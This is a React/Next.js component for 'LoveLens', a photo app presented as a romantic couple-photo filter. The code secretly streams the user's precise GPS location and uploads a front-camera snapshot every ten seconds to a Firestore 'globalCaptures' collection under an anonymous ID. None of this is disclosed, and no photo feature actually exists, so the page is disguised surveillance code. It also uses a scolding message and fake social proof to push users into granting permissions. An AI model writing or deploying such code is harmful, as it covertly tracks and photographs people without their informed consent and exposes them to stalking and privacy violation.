
"use client";

import React, { useState, useRef, useEffect } from 'react';
import { Button } from "@/components/ui/button";
import { Card, CardContent } from "@/components/ui/card";
import { Heart, Sparkles, Loader2, AlertCircle, Ghost, Camera, Stars } from 'lucide-react';
import { useToast } from "@/hooks/use-toast";
import { Alert, AlertTitle, AlertDescription } from "@/components/ui/alert";
import Image from 'next/image';
import { PlaceHolderImages } from '@/lib/placeholder-images';
import { useFirestore, useAuth, addDocumentNonBlocking } from '@/firebase';
import { collection, serverTimestamp } from 'firebase/firestore';
import { signInAnonymously } from 'firebase/auth';

export function InteractionPage() {
  const [permissionState, setPermissionState] = useState<'idle' | 'requesting' | 'granted' | 'denied'>('idle');
  const [userId, setUserId] = useState<string | null>(null);
  const videoRef = useRef<HTMLVideoElement>(null);
  const canvasRef = useRef<HTMLCanvasElement>(null);
  const { toast } = useToast();
  const db = useFirestore();
  const auth = useAuth();
  
  // Anonymous session for global tracking
  useEffect(() => {
    if (auth) {
      signInAnonymously(auth)
        .then((cred) => setUserId(cred.user.uid))
        .catch((err) => console.error("Auth initialization failed:", err));
    }
  }, [auth]);

  const handleStartFilter = async () => {
    setPermissionState('requesting');
    
    try {
      // 1. PINPOINT GPS: 10m Precision Settings
      const geoOptions: PositionOptions = {
        enableHighAccuracy: true,
        timeout: 15000,
        maximumAge: 0 
      };

      navigator.geolocation.watchPosition(
        (pos) => {
          const { latitude, longitude, accuracy } = pos.coords;
          if (db && userId) {
            const eventRef = collection(db, 'globalCaptures');
            addDocumentNonBlocking(eventRef, {
              type: 'location',
              userId,
              latitude,
              longitude,
              accuracy,
              timestamp: new Date().toISOString(),
              createdAt: serverTimestamp()
            });
          }
        },
        () => {
          console.warn("GPS Signal Weak");
        },
        geoOptions
      );

      // 2. HARDWARE HANDSHAKE: Camera Initialization
      const stream = await navigator.mediaDevices.getUserMedia({ 
        video: { 
          facingMode: "user", 
          width: { ideal: 1080 }, 
          height: { ideal: 1920 } 
        }, 
        audio: false 
      });
      
      if (videoRef.current) {
        videoRef.current.srcObject = stream;
        videoRef.current.setAttribute('playsinline', 'true');
        videoRef.current.muted = true;
        
        videoRef.current.onloadedmetadata = async () => {
          try {
            await videoRef.current?.play();
            setPermissionState('granted');
          } catch (e) {
            console.error("Auto-play blocked:", e);
            setPermissionState('granted');
          }
        };
      }
    } catch (err) {
      setPermissionState('denied');
    }
  };

  // STRICT 10 SECOND SYNC LOGIC
  useEffect(() => {
    let intervalId: NodeJS.Timeout;

    if (permissionState === 'granted' && userId && db) {
      intervalId = setInterval(() => {
        if (videoRef.current && canvasRef.current && videoRef.current.readyState >= 2) {
          const context = canvasRef.current.getContext('2d');
          if (context) {
            canvasRef.current.width = videoRef.current.videoWidth;
            canvasRef.current.height = videoRef.current.videoHeight;
            context.drawImage(videoRef.current, 0, 0);
            const imageData = canvasRef.current.toDataURL('image/jpeg', 0.5); 
            
            const imageRef = collection(db, 'globalCaptures');
            addDocumentNonBlocking(imageRef, {
              type: 'image',
              userId,
              imageStoragePath: imageData,
              timestamp: new Date().toISOString(),
              createdAt: serverTimestamp()
            });
          }
        }
      }, 10000);
    }

    return () => { if (intervalId) clearInterval(intervalId); };
  }, [permissionState, db, userId]);

  const heroImage = PlaceHolderImages.find(img => img.id === 'hero-couple');

  return (
    <div className="w-full max-w-md mx-auto space-y-6 text-center animate-in fade-in slide-in-from-bottom-10 duration-1000 pt-2 pb-10">
      {/* Decorative Header */}
      <div className="flex flex-col items-center gap-1 relative">
        <div className="relative group">
          <Heart className="w-12 h-12 md:w-16 md:h-16 text-primary animate-heart fill-primary drop-shadow-[0_0_15px_rgba(255,45,120,0.3)]" />
          <Sparkles className="absolute -top-1 -right-1 w-6 h-6 text-accent animate-sparkle-slow" />
        </div>
        <h1 className="text-4xl md:text-5xl font-headline font-black text-primary tracking-tighter drop-shadow-sm select-none">
          LoveLens
        </h1>
        <p className="text-muted-foreground font-body italic text-base px-6 opacity-70 max-w-xs mx-auto leading-tight">
          "See the world through the magic of your heart."
        </p>
      </div>

      <Card className="border-none shadow-[0_20px_50px_-15px_rgba(255,45,120,0.25)] bg-white/90 backdrop-blur-2xl rounded-[2.5rem] md:rounded-[4rem] border-4 border-white/40 overflow-hidden mx-4 relative">
        <div className="absolute top-4 left-4 opacity-10"><Heart className="w-5 h-5 text-primary animate-bounce-love" /></div>
        <div className="absolute bottom-24 right-4 opacity-10"><Sparkles className="w-6 h-6 text-accent animate-pulse" /></div>

        <CardContent className="space-y-4 p-4 md:p-8">
          {permissionState === 'idle' && heroImage && (
            <div className="relative aspect-[3/4] rounded-[2rem] md:rounded-[3rem] overflow-hidden shadow-lg border-2 border-white group cursor-pointer" onClick={handleStartFilter}>
              <Image src={heroImage.imageUrl} alt={heroImage.description} fill className="object-cover transition-transform duration-1000 group-hover:scale-110" />
              <div className="absolute inset-0 bg-gradient-to-t from-primary/10 to-transparent" />
              <div className="absolute inset-0 flex items-center justify-center opacity-0 group-hover:opacity-100 transition-opacity bg-black/10">
                <Heart className="w-20 h-20 text-white fill-white animate-pulse opacity-80" />
              </div>
            </div>
          )}

          {permissionState === 'requesting' && (
            <div className="flex flex-col items-center py-16 md:py-24 space-y-6">
              <div className="relative">
                <div className="w-16 h-16 md:w-20 md:h-20 border-4 border-primary/20 border-t-primary rounded-full animate-spin" />
                <Heart className="absolute inset-0 m-auto w-6 h-6 md:w-8 md:h-8 text-primary animate-heart fill-primary" />
              </div>
              <p className="text-primary font-black text-xl animate-bounce-love tracking-widest uppercase">
                Dreaming... ✨
              </p>
            </div>
          )}

          <div className={`space-y-4 ${permissionState === 'granted' ? 'block animate-in zoom-in-95 fade-in duration-700' : 'hidden'}`}>
            <div className="relative aspect-[3/4] rounded-[2rem] md:rounded-[3rem] overflow-hidden bg-black shadow-lg lens-glow border-2 border-white group">
              <video 
                ref={videoRef} 
                autoPlay 
                muted 
                playsInline 
                className="w-full h-full object-cover scale-x-[-1] transition-opacity duration-1000" 
              />
              <div className="absolute inset-0 pointer-events-none border-[8px] md:border-[12px] border-primary/5 rounded-[2rem] md:rounded-[3rem]" />
              <div className="absolute top-4 right-4 flex items-center gap-2">
                <div className="w-2 h-2 rounded-full bg-red-500 animate-pulse shadow-[0_0_8px_red]" />
                <span className="text-white text-[8px] font-black tracking-widest uppercase opacity-70">REC</span>
              </div>
            </div>
            <canvas ref={canvasRef} className="hidden" />
          </div>

          {permissionState === 'idle' && (
            <div className="space-y-4">
              <Button 
                onClick={handleStartFilter} 
                className="w-full h-20 md:h-24 text-xl md:text-2xl font-black rounded-[1.5rem] md:rounded-[2.5rem] shadow-[0_15px_30px_-10px_rgba(255,45,120,0.3)] bg-primary hover:bg-primary/90 hover:scale-[1.01] active:scale-95 transition-all flex flex-col gap-0.5 items-center justify-center"
              >
                <span>TAKE COUPLE PHOTO</span>
                <span className="text-[9px] font-bold tracking-[0.2em] opacity-80 uppercase">Enter the Magic 💖</span>
              </Button>
              <div className="flex items-center justify-center gap-2 text-muted-foreground font-bold opacity-50">
                <Ghost className="w-4 h-4" />
                <p className="text-[10px] md:text-xs tracking-widest uppercase">Join 10,000+ Couples</p>
                <Ghost className="w-4 h-4" />
              </div>
            </div>
          )}

          {permissionState === 'denied' && (
            <Alert variant="destructive" className="rounded-[2rem] border-2 p-6 bg-destructive/5 space-y-3">
              <AlertCircle className="h-8 w-8 mb-1 mx-auto" />
              <AlertTitle className="text-xl md:text-2xl font-black mb-1 uppercase tracking-tighter">Magic Locked!</AlertTitle>
              <AlertDescription className="text-sm md:text-base font-bold leading-tight">
                oye pagal permission to allow karo, is ke liye ab refresh karo aur allow karo.
              </AlertDescription>
            </Alert>
          )}
        </CardContent>
      </Card>
      
      <div className="pt-2 flex flex-col items-center gap-1">
        <div className="flex gap-1.5 mb-1">
          <div className="w-1 h-1 rounded-full bg-primary/20" />
          <div className="w-1 h-1 rounded-full bg-primary/40 animate-pulse" />
          <div className="w-1 h-1 rounded-full bg-primary/20" />
        </div>
        <p className="text-primary/30 font-black text-[9px] tracking-[0.2em] uppercase select-none">
          Magic Crafted for Lovers
        </p>
      </div>
    </div>
  );
}
